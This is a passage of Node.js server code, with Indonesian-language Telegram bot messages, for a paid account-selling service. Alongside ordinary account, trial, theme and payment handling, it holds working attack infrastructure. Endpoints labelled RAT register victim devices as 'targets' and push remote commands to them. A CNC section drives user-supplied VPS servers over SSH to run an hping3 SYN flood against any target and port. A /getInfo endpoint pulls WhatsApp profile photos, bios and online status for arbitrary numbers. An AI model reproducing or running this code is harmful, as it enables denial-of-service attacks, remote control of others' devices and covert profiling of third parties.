    "🎭 *PILIH ROLE YANG MAU DIBUAT*\n\nSilahkan pilih role dari tombol di bawah:",
    {
      parse_mode: "Markdown",
      reply_markup: { inline_keyboard: roleButtons },
    });
});

// ─── Callback Handler untuk Tombol ───
bot.on('callback_query', async (query) => {
  const chatId = query.message.chat.id;
  const msgId = query.message.message_id;
  const senderId = query.from.id.toString();
  const data = query.data;

  // ─── TRIAL CALLBACKS ───
  if (data === "trial_cek_status") {
    bot.answerCallbackQuery(query.id, { text: "Sedang mengecek status join..." });

    let allJoined = true;
    let notJoined = [];

    for (const ch of CHANNELS_TO_JOIN) {
      try {
        const res = await bot.getChatMember(ch.id, senderId);
        const status = res.status;
        
        if (status !== 'creator' && status !== 'administrator' && status !== 'member') {
          allJoined = false;
          notJoined.push(ch.name);
        }
      } catch (err) {
        allJoined = false;
        notJoined.push(ch.name + " (Error)");
      }
    }

    if (!allJoined) {
      return bot.editMessageText(
        `❌ *ANDA BELUM JOIN SEMUA!*\n\nAnda belum join: \n${notJoined.map(n => `- ${n}`).join('\n')}\n\nSilahkan join terlebih dahulu lalu cek lagi.`,
        {
          chat_id: chatId, message_id: msgId, parse_mode: "Markdown",
          reply_markup: { inline_keyboard: [[{ text: "✅ CEK STATUS LAGI", callback_data: "trial_cek_status" }]] }
        }
      );
    }

    return bot.editMessageText(
      `✅ *USER TELAH JOIN SEMUA CHANEL DAN GROUP* 🤠\n\nApakah Anda ingin lanjut buat akun trial?\n\nPILIH BUTTON DI BAWAH INI`,
      {
        chat_id: chatId, message_id: msgId, parse_mode: "Markdown",
        reply_markup: { inline_keyboard: [[{ text: "❌ BATAL", callback_data: "trial_batal" }, { text: "✅ LANJUT", callback_data: "trial_lanjut" }]] }
      }
    );
  }

  if (data === "trial_batal") {
    pendingTrial.delete(chatId);
    bot.answerCallbackQuery(query.id, { text: "Dibatalkan" });
    return bot.editMessageText("❌ *Pembuatan akun trial dibatalkan.*", { chat_id: chatId, message_id: msgId, parse_mode: "Markdown" });
  }

  if (data === "trial_lanjut") {
    const db = loadDatabase();
    if (db.find(u => u.trialTaken === senderId)) {
      return bot.answerCallbackQuery(query.id, { text: "Anda sudah pernah trial!", show_alert: true });
    }

    pendingTrial.set(chatId, { step: 'username', username: null, password: null, senderId: senderId });
    bot.answerCallbackQuery(query.id, { text: "Lanjut..." });
    return bot.editMessageText(
      `📝 *SEKARANG ANDA SEDANG PROSES BUAT AKUN TRIAL*\n\nSilahkan kirim *Username Login* yang Anda inginkan:\n\n_Contoh: wahyu_`,
      { chat_id: chatId, message_id: msgId, parse_mode: "Markdown" }
    );
  }

  // ─── CUSTOM AKUN CALLBACKS ───
  if (data.startsWith('ca_role_')) {
    const role = data.replace('ca_role_', '');
    const roleDisplay = {
      developer: "Developer", teamproject: "Team Project", ceo: "CEO",
      highowner: "High Owner", owner: "Owner", admin: "Admin",
      partner: "Partner", moderator: "Moderator", vip: "VIP",
      reseller: "Reseller", member: "Member",
    }[role] || role;

    if (!canCreateRole(senderId, role)) {
      return bot.answerCallbackQuery(query.id, {
        text: `❌ Kamu tidak bisa membuat role ${roleDisplay}`,
        show_alert: true,
      });
    }

    pendingCustomAkun.set(chatId, {
      step: 'username',
      role: role,
      roleDisplay: roleDisplay,
      username: null,
      password: null,
    });

    bot.answerCallbackQuery(query.id, { text: `Role: ${roleDisplay}` });
    bot.editMessageText(
      `✅ Role dipilih: *${roleDisplay}*\n\n` +
      `📝 Sekarang kirim *username* yang mau dibuat:\n\n` +
      `_Contoh: wahyu_`,
      {
        chat_id: chatId,
        message_id: msgId,
        parse_mode: "Markdown",
        reply_markup: {
          inline_keyboard: [[{ text: "❌ Batal", callback_data: "ca_cancel" }]],
        },
      });
    return;
  }

  if (data === 'ca_cancel') {
    pendingCustomAkun.delete(chatId);
    bot.answerCallbackQuery(query.id, { text: "Dibatalkan" });
    bot.editMessageText("❌ *Pembuatan akun dibatalkan.*", {
      chat_id: chatId,
      message_id: msgId,
      parse_mode: "Markdown",
    });
    return;
  }

  // ─── MANAGEMENT ACC/TOLAK (STORAN CREATE AKUN) ───
  if (data.startsWith('mgmt_accept:') || data.startsWith('mgmt_reject:')) {
    const mgmtAction = data.startsWith('mgmt_accept:') ? 'accept' : 'reject';
    const mgmtRequestId = data.split(':')[1];

    // Hanya Main Dev / Team Project yang boleh ACC / TOLAK
    if (senderId !== String(MAIN_DEV_ID) && !isTeam(senderId)) {
      return bot.answerCallbackQuery(query.id, {
        text: "❌ Hanya Main Dev / Team Project yang bisa ACC/TOLAK request.",
        show_alert: true,
      });
    }

    const mgmtRequests = loadManagementRequests();
    const mgmtReq = mgmtRequests[mgmtRequestId];

    if (!mgmtReq) {
      return bot.answerCallbackQuery(query.id, { text: "Request tidak ditemukan.", show_alert: true });
    }

    if (mgmtReq.status !== 'pending') {
      return bot.answerCallbackQuery(query.id, {
        text: `Request sudah ${mgmtReq.status === 'accepted' ? 'DITERIMA' : 'DITOLAK'} sebelumnya.`,
      });
    }

    if (mgmtAction === 'accept') {
      const db = loadDatabase();

      if (db.find(u => u.username === mgmtReq.username)) {
        mgmtReq.status = 'rejected';
        mgmtReq.decidedBy = senderId;
        mgmtReq.decidedAt = new Date().toISOString();
        mgmtReq.note = 'Username sudah dipakai orang lain';
        saveManagementRequests(mgmtRequests);

        bot.editMessageText(
          `❌ REQUEST GAGAL DIPROSES\n\nUsername ${mgmtReq.username} sudah dipakai orang lain.`,
          { chat_id: chatId, message_id: msgId }
        );
        return bot.answerCallbackQuery(query.id, { text: "Username sudah dipakai." });
      }

      const expired = new Date();
      expired.setDate(expired.getDate() + mgmtReq.days);

      const newUser = {
        username: mgmtReq.username,
        password: mgmtReq.password,
        role: mgmtReq.role,
        expiredDate: expired.toISOString().split("T")[0],
        createdBy: mgmtReq.requester,
      };
      db.push(newUser);
      saveDatabase(db);

      mgmtReq.status = 'accepted';
      mgmtReq.decidedBy = senderId;
      mgmtReq.decidedAt = new Date().toISOString();
      saveManagementRequests(mgmtRequests);

      try {
        saveUserLog(mgmtReq.requester, "create", `ACC Create ${mgmtReq.role}`,
          `User: ${mgmtReq.username} | ${mgmtReq.days} Hari | Storan ${STORAN_LABEL} | ACC oleh ${senderId}`);
      } catch (e) {}

      bot.editMessageText(
        `✅ REQUEST DITERIMA — AKUN DIBUAT\n\n` +
        `Username : ${mgmtReq.username}\n` +
        `Role : ${mgmtReq.role.toUpperCase()}\n` +
        `Durasi : ${mgmtReq.days} Days\n` +
        `Expired : ${expired.toISOString().split("T")[0]}\n` +
        `Requester : ${mgmtReq.requester}\n` +
        `Di-ACC oleh : ${senderId}`,
        { chat_id: chatId, message_id: msgId }
      );

      console.log(`[MANAGEMENT] Request ${mgmtRequestId} DITERIMA → akun ${mgmtReq.username} dibuat`);
      return bot.answerCallbackQuery(query.id, { text: "✅ Akun berhasil dibuat!" });
    }

    // ─── TOLAK ───
    mgmtReq.status = 'rejected';
    mgmtReq.decidedBy = senderId;
    mgmtReq.decidedAt = new Date().toISOString();
    saveManagementRequests(mgmtRequests);

    bot.editMessageText(
      `❌ REQUEST DITOLAK\n\n` +
      `Username : ${mgmtReq.username}\n` +
      `Role : ${mgmtReq.role.toUpperCase()}\n` +
      `Requester : ${mgmtReq.requester}\n` +
      `Ditolak oleh : ${senderId}`,
      { chat_id: chatId, message_id: msgId }
    );

    console.log(`[MANAGEMENT] Request ${mgmtRequestId} DITOLAK`);
    return bot.answerCallbackQuery(query.id, { text: "Request ditolak." });
  }

  bot.answerCallbackQuery(query.id);
});

// ─── Text Input Handler ───
bot.on('message', async (msg) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id.toString();
  const text = msg.text?.trim();

  if (!text || text.startsWith('/')) return;

  // ─── TRIAL FLOW ───
  const trialState = pendingTrial.get(chatId);
  if (trialState) {
    if (trialState.step === 'username') {
      if (text.length < 3) return bot.sendMessage(chatId, "⚠️ Username minimal 3 karakter. Coba lagi:");

      const db = loadDatabase();
      if (db.find(u => u.username === text)) {
        return bot.sendMessage(chatId, `❌ Username *${text}* sudah terdaftar! Silahkan kirim username lain:`, { parse_mode: "Markdown" });
      }

      trialState.username = text;
      trialState.step = 'password';
      pendingTrial.set(chatId, trialState);

      return bot.sendMessage(chatId, `✅ *Username : ${text}* tersimpan.\n\nSilahkan kirimkan *Password* untuk login:\n\n_Contoh: 9281_`, { parse_mode: "Markdown" });
    }

    if (trialState.step === 'password') {
      if (text.length < 3) return bot.sendMessage(chatId, "⚠️ Password minimal 3 karakter. Coba lagi:");

      trialState.password = text;
      trialState.step = 'done';

      const db = loadDatabase();
      const expired = new Date();
      expired.setDate(expired.getDate() + 1);

      const newAccount = {
        username: trialState.username,
        password: trialState.password,
        role: 'member',
        expiredDate: expired.toISOString().split("T")[0],
        createdBy: senderId,
        createdAt: new Date().toISOString(),
        isTrial: true,
        trialTaken: senderId 
      };

      db.push(newAccount);
      saveDatabase(db);
      pendingTrial.delete(chatId);

      const suksesText = `✅ *AKUN TRIAL BERHASIL DIBUAT!*\n\n👤 Username : *${trialState.username}*\n🔐 Password : *${trialState.password}*\n\n⏳ *INGAT HANYA TRIAL 1 DAY YA,AMBIL APK KE GRUP https://t.me/fluxoustor* \n\nSilahkan pilih menu di bawah ini:`;
      const suksesButtons = [[{ text: "💳 HARGA AKSES", url: "https://t.me/wahyustor" }, { text: "👨‍💻 DEVELOPER", url: "https://t.me/wahyuxfluxou" }]];

      await bot.sendMessage(chatId, suksesText, { parse_mode: "Markdown", reply_markup: { inline_keyboard: suksesButtons } });

      const senderUsername = msg.from.username ? `@${msg.from.username}` : msg.from.first_name;
      const logText = `🆕 *TRIAL AKUN BARU*\n\n👤 *Username:* ${trialState.username}\n🔐 *Password:* ${trialState.password}\n⏳ *Durasi:* 1 Hari\n📅 *Expired:* ${expired.toISOString().split("T")[0]}\n\n👤 *Dibuat Oleh:* [${senderUsername}](tg://user?id=${senderId})`;
        
      try {
        await bot.sendMessage(TRIAL_LOG_ID, logText, { parse_mode: "Markdown", disable_web_page_preview: true });
      } catch (err) {
        console.log("[TG] Gagal kirim log trial:", err.message);
      }
      return;
    }
  }

  // ─── CUSTOM AKUN FLOW ───
  const state = pendingCustomAkun.get(chatId);
  if (!state) return;

  if (state.step === 'username') {
    if (text.length < 3) {
      return bot.sendMessage(chatId, "⚠️ Username minimal 3 karakter. Coba lagi:");
    }
    state.username = text;
    state.step = 'password';
    pendingCustomAkun.set(chatId, state);
    return bot.sendMessage(chatId,
      `✅ Username: *${text}*\n\n🔐 Sekarang kirim *password*:\n\n_Contoh: 928_`,
      { parse_mode: "Markdown" });
  }

  if (state.step === 'password') {
    if (text.length < 3) {
      return bot.sendMessage(chatId, "⚠️ Password minimal 3 karakter. Coba lagi:");
    }
    state.password = text;
    state.step = 'days';
    pendingCustomAkun.set(chatId, state);
    return bot.sendMessage(chatId,
      `✅ Password diterima.\n\n📅 Sekarang kirim *durasi (hari)*:\n\n_Contoh: 9999_`,
      { parse_mode: "Markdown" });
  }

  if (state.step === 'days') {
    const days = parseInt(text);
    if (isNaN(days) || days < 1 || days > 9999) {
      return bot.sendMessage(chatId, "⚠️ Durasi harus angka 1-9999. Coba lagi:");
    }

    const db = loadDatabase();
    if (db.find(u => u.username === state.username)) {
      pendingCustomAkun.delete(chatId);
      return bot.sendMessage(chatId,
        `❌ Username *${state.username}* sudah terdaftar!\n\nKetik /customakun untuk mulai lagi.`,
        { parse_mode: "Markdown" });
    }

    const expired = new Date();
    expired.setDate(expired.getDate() + days);

    const newAccount = {
      username: state.username,
      password: state.password,
      role: state.role,
      expiredDate: expired.toISOString().split("T")[0],
      createdBy: senderId,
      createdAt: new Date().toISOString(),
    };

    db.push(newAccount);
    saveDatabase(db);

    saveUserLog(senderId, "create", `Custom Create ${state.role}`,
      `User: ${state.username} | Days: ${days}`);

    pendingCustomAkun.delete(chatId);

    bot.sendMessage(chatId,
      `✅ *AKUN BERHASIL DIBUAT!*\n\n` +
      `👤 Username: *${state.username}*\n` +
      `🔐 Password: *${state.password}*\n` +
      `🛡️ Role: *${state.roleDisplay}*\n` +
      `⏳ Durasi: *${days} Hari*\n` +
      `📅 Expired: *${expired.toISOString().split("T")[0]}*`,
      { parse_mode: "Markdown" });

    const senderName = msg.from.first_name || msg.from.username || "Unknown";
    const senderUsername = msg.from.username ? `@${msg.from.username}` : senderName;

    const logText =
  `🆕 *NEW CUSTOM AKUN*\n\n` +
  `👤 *USERNAME:* ${state.username}\n` +
  `🛡️ *ROLE:* ${state.roleDisplay}\n` +
  `📅 *DAYS:* ${days}\n` +
  `📅 *EXPIRED:* ${expired.toISOString().split("T")[0]}\n\n` +
  `👤 *Dibuat Oleh:* [${senderUsername}](tg://user?id=${senderId})\n` +
  `_Password dikirim ke DM pembuat._`;

    for (const groupId of NOTIFCREATE_GROUPS) {
      try {
        await bot.sendMessage(groupId, logText, {
          parse_mode: "Markdown",
          disable_web_page_preview: true,
        });
      } catch (err) {
        console.log(`[TG] Gagal kirim log ke ${groupId}:`, err.message);
      }
    }
  }
});

// ─────────────────────────────────────────────────────────────
// 🎁 FITUR TRIAL MEMBER 1 HARI (COMMAND /gettrial)
// ─────────────────────────────────────────────────────────────
bot.onText(/^\/gettrial$/, async (msg) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id.toString();

  const db = loadDatabase();
  const existing = db.find(u => u.trialTaken === senderId);
  
  if (existing) {
    return bot.sendMessage(chatId, 
      `❌ *AKSES DITOLAK!*\n\n` +
      `Akun Telegram Anda sudah pernah mengklaim *Akun Trial 1 Hari*.\n` +
      `1 Akun Telegram hanya bisa klaim 1x Trial.\n\n` +
      `Jika ingin akses full, silahkan beli di channel kami.`, 
      { parse_mode: "Markdown" }
    );
  }

  const text = `👋 *Halo ${msg.from.first_name}!*\n\n` +
    `Untuk mengklaim *Akun Trial 1 Hari*, Anda wajib join Channel/Grup di bawah ini:\n\n` +
    CHANNELS_TO_JOIN.map((c, i) => `${i + 1}. ${c.name}`).join('\n') +
    `\n\nSilahkan join terlebih dahulu, lalu klik tombol *CEK STATUS* di bawah.`;

  const buttons = [
    [
      { text: "📢 CHANEL", url: "https://t.me/wahyustorr" },
      { text: "📢 GROUP", url: "https://t.me/fluxoustor" }
    ],
    [
      { text: "✅ CEK STATUS", callback_data: "trial_cek_status" }
    ]
  ];

  bot.sendMessage(chatId, text, {
    parse_mode: "Markdown",
    reply_markup: { inline_keyboard: buttons }
  });
});

// ─────────────────────────────────────────────────────────────
// 15. UID & RAT ENDPOINTS
// ─────────────────────────────────────────────────────────────
app.post('/api/generate-uid', (req, res) => {
    const { username } = req.body;
    if (!username) return res.status(400).json({ success: false, error: 'Username required' });

    let uids = readDB(FILES.UIDS);
    const existingUid = uids.find(u => u.username === username);
    if (existingUid) return res.json({ success: true, uid: existingUid.uid, isNew: false, usedBy: existingUid.usedBy || [] });

    let uid = generateUID();
    while (uids.some(u => u.uid === uid)) uid = generateUID();

    const newUidEntry = { username, uid, createdAt: new Date().toISOString(), usedBy: [] };
    uids.push(newUidEntry);
    saveDatabaseX(FILES.UIDS, uids);
    res.json({ success: true, uid: uid, isNew: true, usedBy: [] });
});

app.get('/api/get-uid/:username', (req, res) => {
    let uids = readDB(FILES.UIDS);
    const userUid = uids.find(u => u.username === req.params.username);
    if (!userUid) return res.status(404).json({ success: false, error: 'UID not found' });
    res.json({ success: true, uid: userUid.uid, usedBy: userUid.usedBy || [] });
});

app.post('/api/validate-uid', (req, res) => {
    const { uid } = req.body;
    if (!uid) return res.status(400).json({ success: false });
    let uids = readDB(FILES.UIDS);
    const validUid = uids.find(u => u.uid === uid);
    if (!validUid) return res.status(404).json({ success: false });
    res.json({ success: true, username: validUid.username, usedBy: validUid.usedBy || [] });
});

app.post('/api/register-device', (req, res) => {
    const { deviceId, model, uid, battery } = req.body;
    if (!uid || !deviceId) return res.status(400).json({ success: false });
    const uids = readDB(FILES.UIDS);
    const validUid = uids.find(u => u.uid === uid);
    if (!validUid) return res.status(400).json({ success: false });

    let targets = readDB(FILES.TARGETS);
    let index = targets.findIndex(t => t.uid === uid || t.id === deviceId);
    const entry = { id: deviceId, uid, admin: validUid.username, model: model || 'Unknown', status: 'Online', battery: battery || '100', lastSeen: new Date().toISOString() };
    if (index !== -1) targets[index] = { ...targets[index], ...entry };
    else targets.push({ ...entry, registeredAt: new Date().toISOString() });
    
    saveDatabaseX(FILES.TARGETS, targets);
    res.json({ success: true, device: entry });
});

app.post('/api/send-command', (req, res) => {
    const { deviceId, uid, command, extra } = req.body;
    if (uid) { io.to(uid).emit('new_command', { command, extra }); io.to(uid).emit('receive_command', { command, extra }); }
    else if (deviceId) { io.to(deviceId).emit('new_command', { command, extra }); io.to(deviceId).emit('receive_command', { command, extra }); }
    res.json({ status: 'sent' });
});

app.post('/api/post-response/:id', (req, res) => {
    io.to('ADMIN_ROOM').emit('new_response', { deviceId: req.params.id, ...req.body });
    res.json({ status: 'broadcasted' });
});

app.post('/api/post-notification/:id', (req, res) => {
    io.to('ADMIN_ROOM').emit('new_notification', { targetId: req.params.id, ...req.body });
    res.json({ status: 'saved' });
});

app.get('/api/get-devices', (req, res) => {
    let targets = readDB(FILES.TARGETS);
    if (req.query.uid) targets = targets.filter(t => t.uid === req.query.uid);
    res.json({ success: true, devices: targets });
});

// ─────────────────────────────────────────────────────────────
// 16. VPS / CNC
// ─────────────────────────────────────────────────────────────
function connectToAllVPS() {
  if (!cncActive) return;
  console.log("🔄 Connecting to all VPS servers...");

  for (const vps of vpsList) {
    if (vpsConnections[vps.host]) continue;
    const conn = new Client();
    conn.on('ready', () => {
      if (!cncActive) { conn.end(); return; }
      console.log(`✅ Connected to VPS: ${vps.host}`);
      vpsConnections[vps.host] = conn;
      conn.on('close', () => {
        console.log(`🔌 Disconnected: ${vps.host}`);
        delete vpsConnections[vps.host];
        if (cncActive) { setTimeout(connectToAllVPS, 5000); }
      });
    });
    conn.on('error', (err) => console.log(`❌ Failed: ${vps.host} - ${err.message}`));
    conn.connect({ host: vps.host, username: vps.username, password: vps.password, readyTimeout: 5000 });
  }
}

if (fs.existsSync(VPS_FILE)) {
  try {
    vpsList = JSON.parse(fs.readFileSync(VPS_FILE, 'utf8'));
    console.log("📥 VPS list loaded.");
    connectToAllVPS();
  } catch (e) { console.error("❌ Failed to load VPS list:", e.message); }
}

// ─────────────────────────────────────────────────────────────
// 17. GET USER BY KEY
// ─────────────────────────────────────────────────────────────
function getUserByKey(key) {
  const keyInfo = activeKeys[key];
  if (!keyInfo) return null;
  if (keyInfo.expires && Date.now() > keyInfo.expires) {
    delete activeKeys[key];
    saveActiveKeys();
    return null;
  }
  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  return user ? keyInfo.username : null;
}

// ─────────────────────────────────────────────────────────────
// 18. THEME ENDPOINTS
// ─────────────────────────────────────────────────────────────
app.get("/getThemeSetting", (req, res) => {
  const { key } = req.query;
  if (!key) return res.json({ valid: false, message: "Key required" });

  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false, message: "Invalid session key" });

  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  if (!user) return res.json({ valid: false, message: "User not found" });

  const settings = loadThemeSettings();
  const userSetting = settings[user.username] || {
    bgType: 'black_grey', bgImage: null, bgOverlay: 0.5,
    styleType: 'purple', glowIntensity: 0.0,
  };

  res.json({
    valid: true,
    username: user.username,
    bgType: userSetting.bgType || 'black_grey',
    bgImage: userSetting.bgImage || null,
    bgOverlay: userSetting.bgOverlay ?? 0.5,
    styleType: userSetting.styleType || 'purple',
    glowIntensity: userSetting.glowIntensity ?? 0.0,
  });
});

app.post("/setThemeSetting", (req, res) => {
  const { key, bgType, bgImage, bgOverlay, styleType, glowIntensity } = req.body;
  if (!key) return res.json({ valid: false, message: "Key required" });

  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false, message: "Invalid session key" });

  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  if (!user) return res.json({ valid: false, message: "User not found" });

  const settings = loadThemeSettings();
  settings[user.username] = {
    bgType: bgType || 'black_grey',
    bgImage: bgImage || null,
    bgOverlay: bgOverlay ?? 0.5,
    styleType: styleType || 'purple',
    glowIntensity: glowIntensity ?? 0.0,
    updatedAt: new Date().toISOString(),
  };
  saveThemeSettings(settings);

  res.json({ valid: true, message: "Theme settings saved", settings: settings[user.username] });
});

app.post("/uploadThemeImage", async (req, res) => {
  const { key, image } = req.body;
  if (!key) return res.json({ valid: false, message: "Key required" });

  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false, message: "Invalid session key" });

  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  if (!user) return res.json({ valid: false, message: "User not found" });
  if (!image) return res.json({ valid: false, message: "Image data required" });

  try {
    if (!fs.existsSync(THEME_IMAGES_PATH)) {
      fs.mkdirSync(THEME_IMAGES_PATH, { recursive: true });
    }

    const timestamp = Date.now();
    const safeUsername = user.username.replace(/[^a-zA-Z0-9]/g, '_');
    const filename = `${safeUsername}_${timestamp}.jpg`;
    const filePath = path.join(THEME_IMAGES_PATH, filename);

    let base64Data = image;
    if (base64Data.includes(',')) base64Data = base64Data.split(',')[1];

    fs.writeFileSync(filePath, Buffer.from(base64Data, 'base64'));

    const imageUrl = `${SERVER_URL}/theme_images/${filename}`;

    const settings = loadThemeSettings();
    if (!settings[user.username]) settings[user.username] = {};
    settings[user.username].bgImage = imageUrl;
    settings[user.username].bgType = 'custom_image';
    settings[user.username].updatedAt = new Date().toISOString();
    saveThemeSettings(settings);

    res.json({ valid: true, imageUrl: imageUrl, message: "Image uploaded successfully" });
  } catch (err) {
    res.status(500).json({ valid: false, message: err.message || "Failed to upload image" });
  }
});

app.post("/deleteThemeImage", (req, res) => {
  const { key } = req.body;
  if (!key) return res.json({ valid: false, message: "Key required" });

  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false, message: "Invalid session key" });

  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  if (!user) return res.json({ valid: false, message: "User not found" });

  const settings = loadThemeSettings();
  if (settings[user.username]) {
    const oldImage = settings[user.username].bgImage;
    if (oldImage) {
      try {
        const filename = oldImage.split('/').pop();
        if (filename) {
          const filePath = path.join(THEME_IMAGES_PATH, filename);
          if (fs.existsSync(filePath)) fs.unlinkSync(filePath);
        }
      } catch (err) {}
    }

    settings[user.username].bgImage = null;
    settings[user.username].bgType = 'black_grey';
    settings[user.username].updatedAt = new Date().toISOString();
    saveThemeSettings(settings);
  }

  res.json({ valid: true, message: "Image deleted" });
});

app.use('/theme_images', express.static(THEME_IMAGES_PATH));

app.use((req, res, next) => {
  res.header("Access-Control-Allow-Origin", "*");
  res.header("Access-Control-Allow-Methods", "GET, POST, PUT, DELETE, OPTIONS");
  res.header("Access-Control-Allow-Headers", "Origin, X-Requested-With, Content-Type, Accept, Authorization");
  if (req.method === 'OPTIONS') return res.sendStatus(200);
  next();
});

// ─────────────────────────────────────────────────────────────
// 19. VPS ENDPOINTS
// ─────────────────────────────────────────────────────────────
app.get("/myServer", (req, res) => {
  const key = req.query.key;
  const username = getUserByKey(key);
  if (!username) return res.status(401).json({ error: "Invalid session key" });

  const userVPS = vpsList.filter(vps => vps.owner === username);
  res.json(userVPS);
});

app.post("/addServer", (req, res) => {
  const { key, host, username: sshUser, password } = req.body;
  const owner = getUserByKey(key);
  if (!owner) return res.status(401).json({ error: "Invalid session key" });
  if (!host || !sshUser || !password) return res.status(400).json({ error: "Missing fields" });

  const newVPS = { host, username: sshUser, password, owner };
  vpsList.push(newVPS);
  fs.writeFileSync(VPS_FILE, JSON.stringify(vpsList, null, 2));
  res.json({ success: true, message: "VPS added" });
});

app.post("/delServer", (req, res) => {
  const { key, host } = req.body;
  const owner = getUserByKey(key);
  if (!owner) return res.status(401).json({ error: "Invalid session key" });

  const before = vpsList.length;
  vpsList = vpsList.filter(vps => !(vps.host === host && vps.owner === owner));
  fs.writeFileSync(VPS_FILE, JSON.stringify(vpsList, null, 2));

  const deleted = before !== vpsList.length;
  res.json({ success: deleted, message: deleted ? "VPS deleted" : "VPS not found" });
});

app.post("/sendCommand", (req, res) => {
  const { key, target, port, duration } = req.body;
  const owner = getUserByKey(key);
  if (!owner) return res.status(401).json({ error: "Invalid session key" });
  if (!target || !port || !duration) return res.status(400).json({ error: "Missing fields" });

  const userVPS = vpsList.filter(vps => vps.owner === owner);
  if (userVPS.length === 0) return res.status(400).json({ error: "No VPS available for this user" });

  for (const vps of userVPS) {
    const conn = vpsConnections[vps.host];
    if (!conn) continue;

    const command = `screen -dmS hping3 -S --flood ${target} -p ${port}`;
    const killCmd = `sleep ${duration}; pkill screen`;

    conn.exec(`${command} && ${killCmd}`, (err, stream) => {
      if (err) return console.error(`❌ Exec error on ${vps.host}:`, err.message);
      stream.on('close', (code) => {
        console.log(`✅ Command done on ${vps.host} (code: ${code})`);
      });
    });
  }

  res.json({ success: true, message: `Command sent to ${userVPS.length} VPS` });
});

// ─────────────────────────────────────────────────────────────
// 20. DATABASE FUNCTIONS
// ─────────────────────────────────────────────────────────────
function loadDatabase() {
  if (!fs.existsSync(DB_PATH)) {
    fs.writeFileSync(DB_PATH, JSON.stringify([]));
  }
  const data = JSON.parse(fs.readFileSync(DB_PATH));
  return data;
}

function saveDatabase(data) {
  try {
    const tempPath = DB_PATH + '.tmp';
    fs.writeFileSync(tempPath, JSON.stringify(data, null, 2));
    fs.renameSync(tempPath, DB_PATH);
  } catch (err) {
    fs.writeFileSync(DB_PATH, JSON.stringify(data, null, 2));
  }
}

function generateKey() {
  return crypto.randomBytes(8).toString("hex");
}

function isExpired(user) {
  return new Date(user.expiredDate) < new Date();
}

// ─────────────────────────────────────────────────────────────
// 21. GET INFO & KEY HELPERS
// ─────────────────────────────────────────────────────────────
app.get("/getInfo", async (req, res) => {
  const { key, number } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false });

  const bizKeys = Object.keys(biz);
  if (!bizKeys.length) return res.json({ valid: false, message: "No connection" });

  const sock = biz[bizKeys[Math.floor(Math.random() * bizKeys.length)]];
  const jid = number.includes("@") ? number : number + "@s.whatsapp.net";

  try {
    const ppUrl = await sock.profilePictureUrl(jid, 'image').catch(() => null);
    const statusObj = await sock.fetchStatus(jid).catch(() => null);
    const check = await sock.onWhatsApp(number).catch(() => []);
    const info = check[0] || {};

    return res.json({
      valid: true,
      number: number,
      photo: ppUrl || "https://static.vecteezy.com/system/resources/previews/009/292/244/non_2x/default-avatar-icon-of-social-media-user-vector.jpg",
      bio: statusObj?.status || "No bio",
      online: !!statusObj?.lastSeen,
      type: info.biz ? "business" : "personal"
    });
  } catch (err) {
    return res.json({ valid: false, message: "Query failed" });
  }
});

const KEY_LIST_FILE = path.join(__dirname, 'keyList.json');

function loadKeyList() {
  try {
    return JSON.parse(fs.readFileSync(KEY_LIST_FILE, 'utf8'));
  } catch {
    return [];
  }
}

function saveKeyList(list) {
  fs.writeFileSync(KEY_LIST_FILE, JSON.stringify(list, null, 2));
}

function recordKey({ username, key, role, ip, androidId }) {
  const list = loadKeyList();
  const stamp = new Date().toISOString();
  const idx = list.findIndex(e => e.username === username);

  if (idx !== -1) {
    list[idx] = { username, lastLogin: stamp, sessionKey: key, ipAddress: ip, androidId };
  } else {
    list.push({ username, lastLogin: stamp, sessionKey: key, ipAddress: ip, androidId });
  }

  saveKeyList(list);
}

// ─────────────────────────────────────────────────────────────
// 22. PAKASIR ENDPOINTS
// ─────────────────────────────────────────────────────────────
app.post("/createOrder", async (req, res) => {
    const { username, password, roleId, amount } = req.body;

    if (!username || !password || !roleId || !amount) {
        return res.json({ success: false, message: "Data tidak lengkap" });
    }

    const db = loadDatabase();
    if (db.find(u => u.username === username)) {
        return res.json({ success: false, message: "Username sudah dipakai!" });
    }

    const rolePrices = {
        'member_7hari': { name: 'MEMBER 7 HARI', role: 'member', day: 7 },
        'full_update': { name: 'FULL UPDATE', role: 'member', day: 9999 },
        'reseller': { name: 'RESELLER', role: 'reseller', day: 9999 },
        'vip': { name: 'VIP', role: 'vip', day: 9999 },
        'owner': { name: 'OWNER', role: 'owner', day: 9999 },
        'high_owner': { name: 'HIGH OWNER', role: 'high_admin', day: 9999 },
        'ceo': { name: 'CEO', role: 'ceo', day: 9999 },
        'team_project': { name: 'TEAM PROJECT', role: 'team_project', day: 9999 },
    };

    const role = rolePrices[roleId];
    if (!role) {
        return res.json({ success: false, message: "Role tidak valid" });
    }

    const orderId = `EXO${Date.now()}`;
    const payment = await pakasirCreateQris(orderId, amount);

    if (!payment || !payment.payment_number) {
        return res.json({ success: false, message: "Gagal generate QRIS" });
    }

    const orderData = {
        username, password, roleId,
        roleName: role.name,
        price: amount,
        role: role.role,
        day: role.day,
        step: 'waiting_payment',
        orderId,
        paymentNumber: payment.payment_number,
        createdAt: Date.now(),
        pollTimer: null, expireTimer: null, completedAt: null,
    };

    global.orders.set(orderId, orderData);

    const maxChecks = Math.ceil((PAKASIR_EXPIRE_MINUTES * 60) / PAKASIR_CHECK_INTERVAL);
    let checkCount = 0;

    const pollTimer = setInterval(async () => {
        checkCount++;
        const currentOrder = global.orders.get(orderId);
        if (!currentOrder || currentOrder.step !== 'waiting_payment') {
            clearInterval(pollTimer);
            return;
        }

        try {
            const trx = await pakasirCheckStatus(orderId, amount);

            if (trx && trx.status === 'completed') {
                clearOrderTimers(currentOrder);
                clearInterval(pollTimer);

                const expired = new Date();
                expired.setDate(expired.getDate() + currentOrder.day);
                const expiredStr = expired.toISOString().split('T')[0];

                const newUser = {
                    username: currentOrder.username,
                    password: currentOrder.password,
                    role: currentOrder.role,
